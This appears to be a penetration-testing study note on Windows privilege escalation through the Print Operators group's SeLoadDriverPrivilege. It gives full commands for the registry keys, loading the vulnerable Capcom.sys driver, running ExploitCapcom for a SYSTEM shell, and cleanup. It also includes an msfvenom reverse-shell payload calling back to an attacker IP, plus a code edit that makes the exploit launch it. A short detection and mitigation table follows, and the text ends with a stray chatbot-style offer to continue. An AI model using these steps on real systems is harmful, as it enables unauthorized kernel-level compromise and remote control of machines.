# 08 — Print Operators Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user is a member of the `Print Operators` group on a legacy Windows system (Pre-Win 10 1803).
>
> **FLOW:** VERIFY PRIVILEGE → CONFIGURE REGISTRY → LOAD CAPCOM.SYS → EXECUTE EXPLOIT → SYSTEM
>
> **PRIMARY CHECKS:** `whoami /priv`, `SeLoadDriverPrivilege`, `EoPLoadDriver.exe`, `ExploitCapcom.exe`
>
> **GOAL:** Leverage `SeLoadDriverPrivilege` to load a vulnerable kernel driver (Capcom.sys) and execute arbitrary shellcode to steal a SYSTEM token.

---

## 🎯 OBJECTIVE

Exploit the `SeLoadDriverPrivilege` granted to the `Print Operators` group. By configuring the registry to point to a vulnerable driver like `Capcom.sys` and forcing the OS to load it, you can interact with the driver to execute code in kernel space, effectively escalating to `NT AUTHORITY\SYSTEM`.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag this group membership and privilege
.\winPEAS.exe quiet cmd
```

## Manual

### Privilege Verification

```cmd
# Check current token privileges
whoami /priv

# Look for:
# SeLoadDriverPrivilege    Load and unload device drivers    Disabled
```

> [!CHECK]  
> **Look for:**
> - Membership in `BUILTIN\Print Operators`.
> - `SeLoadDriverPrivilege` assigned to the user (even if Disabled, it can be enabled programmatically).
> - **OS Version:** This attack is largely **MITIGATED** on Windows 10 Version 1803 and later. Check `systeminfo` to confirm the build.

---

# 🧭 02 — DECISION TREE

```text
                     PRINT OPERATORS GROUP
                          │
                          ▼
                 Check OS Version
                    │           │
             Win 10 >= 1803   Win 10 < 1803 / Server 2016
                    │           │
                    ▼           ▼
              Attack Fails    Check SeLoadDriverPrivilege
              (Mitigated)           │
                                    ▼
                              Enable Privilege
                              (EoPLoadDriver)
                                    │
                                    ▼
                              Configure Registry
                              (HKCU\...\CurrentControlSet)
                                    │
                                    ▼
                              Load Capcom.sys
                                    │
                                    ▼
                              Execute ExploitCapcom.exe
                                    │
                                    ▼
                              SYSTEM Shell
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Capcom.sys Driver Injection

> [!WHEN]  
> Target is running a vulnerable Windows version and you have write access to place the driver and exploit binary.

### CHECK
Verify the required tools (`EoPLoadDriver.exe`, `Capcom.sys`, `ExploitCapcom.exe`) are present on the target (e.g., in `C:\Tools\`).

### EXPLOIT
```cmd
# 1. Configure the Registry to point to the driver
reg add HKCU\System\CurrentControlSet\CAPCOM /v ImagePath /t REG_SZ /d "\??\C:\Tools\Capcom.sys"
reg add HKCU\System\CurrentControlSet\CAPCOM /v Type /t REG_DWORD /d 1

# 2. Enable SeLoadDriverPrivilege and Load the Driver
# (EoPLoadDriver handles enabling the privilege and calling NtLoadDriver)
EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys

# Expected output:
# [+] Enabling SeLoadDriverPrivilege
# [+] SeLoadDriverPrivilege Enabled
# [+] Loading Driver: \Registry\User\...\Capcom
# NTSTATUS: 00000000, WinError: 0

# 3. Trigger the driver vulnerability to spawn a SYSTEM shell
cd C:\Tools\ExploitCapcom
ExploitCapcom.exe
```

### VERIFY
The `ExploitCapcom.exe` binary will automatically launch a new `cmd.exe` process running as `NT AUTHORITY\SYSTEM`.

---

## Attack Vector 2 — Custom Reverse Shell Payload

> [!WHEN]  
> The default `ExploitCapcom.exe` pops a local shell, but you need a reverse shell back to your attack machine (e.g., over RDP without clipboard access).

### EXPLOIT
```bash
# 1. Generate a reverse shell executable (Attack Machine)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.200 LPORT=443 -f exe -o revshell.exe
```

```c
// 2. Modify the ExploitCapcom source code (ExploitCapcom.cpp line ~292)
// Change the command line to point to your reverse shell:
TCHAR CommandLine[] = TEXT("C:\\ProgramData\\revshell.exe");

// Recompile the exploit, transfer to target, and run as normal.
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# In the newly spawned shell:
whoami
# Expected: nt authority\system

whoami /priv
# Expected: Full list of SYSTEM privileges
```

> [!SUCCESS]  
> You have successfully loaded a kernel driver and achieved SYSTEM-level execution.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving vulnerable drivers loaded in the kernel is extremely dangerous and highly detectable.

### Action
```cmd
# 1. Unload the driver (if the exploit didn't do it automatically)
# EoPLoadDriver does not have a built-in unload flag, so we use a custom tool or reboot.
# Alternatively, delete the registry key to prevent it from loading on next boot.

# 2. Delete the registry key
reg delete HKCU\System\CurrentControlSet\Capcom /f

# 3. Remove dropped binaries
del C:\Tools\Capcom.sys
del C:\Tools\EoPLoadDriver.exe
del C:\Tools\ExploitCapcom\ExploitCapcom.exe
del C:\ProgramData\revshell.exe
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PRINT OPERATORS / SELOADDRIVER
│
├── Verify OS Version (< Win 10 1803)
├── Add Registry Keys (HKCU\...\CAPCOM)
├── Enable Privilege & Load Driver (EoPLoadDriver)
├── Trigger Vulnerability (ExploitCapcom)
└── Verify SYSTEM → Cleanup Registry & Files
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Privilege|`whoami /priv \| findstr SeLoadDriver`|
|Add Reg Key (Path)|`reg add HKCU\System\CurrentControlSet\CAPCOM /v ImagePath /t REG_SZ /d "\??\C:\Tools\Capcom.sys"`|
|Add Reg Key (Type)|`reg add HKCU\System\CurrentControlSet\CAPCOM /v Type /t REG_DWORD /d 1`|
|Load Driver|`EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys`|
|Execute Exploit|`ExploitCapcom.exe`|
|Cleanup Registry|`reg delete HKCU\System\CurrentControlSet\Capcom /f`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Driver Loading|Event ID 4697 (Service installed in kernel); Sysmon Event ID 6|Enable Microsoft Defender Application Control (WDAC); Block unsigned drivers|
|Registry Abuse|Event ID 4657 (Registry value modified under CurrentControlSet)|Monitor `HKCU\System\CurrentControlSet` for unusual keys|
|Capcom.sys Usage|Presence of known vulnerable driver hashes|Maintain an updated blocklist of vulnerable drivers (e.g., Microsoft's Vulnerable Driver Blocklist)|
|OS Mitigation|N/A|Upgrade to Windows 10 1803+ or Server 2019+ (Restricts HKCU driver loading)|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Kernel is king.** The ability to load a driver is the ability to execute code in ring 0. While `Capcom.sys` is a classic, the underlying vulnerability (`SeLoadDriverPrivilege`) remains a critical misconfiguration. Always check the OS build first—Microsoft patched the HKCU registry loophole in 2018, rendering this specific technique obsolete on modern systems.

> [!TLDR]  
> **1. Check OS Build → 2. Config Registry → 3. EoPLoadDriver (Capcom.sys) → 4. ExploitCapcom → 5. SYSTEM → 6. CLEANUP.**

---

This completes the **Print Operators** note! 

We have covered the major Windows Privilege Escalation and Post-Exploitation vectors. Would you like to proceed to **08_ACTIVE_DIRECTORY** (e.g., `00_AD_QUICKSTART`, `01_Kerberoasting`, `02_AS-REP_Roasting`), or is there another specific topic you'd like to tackle?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

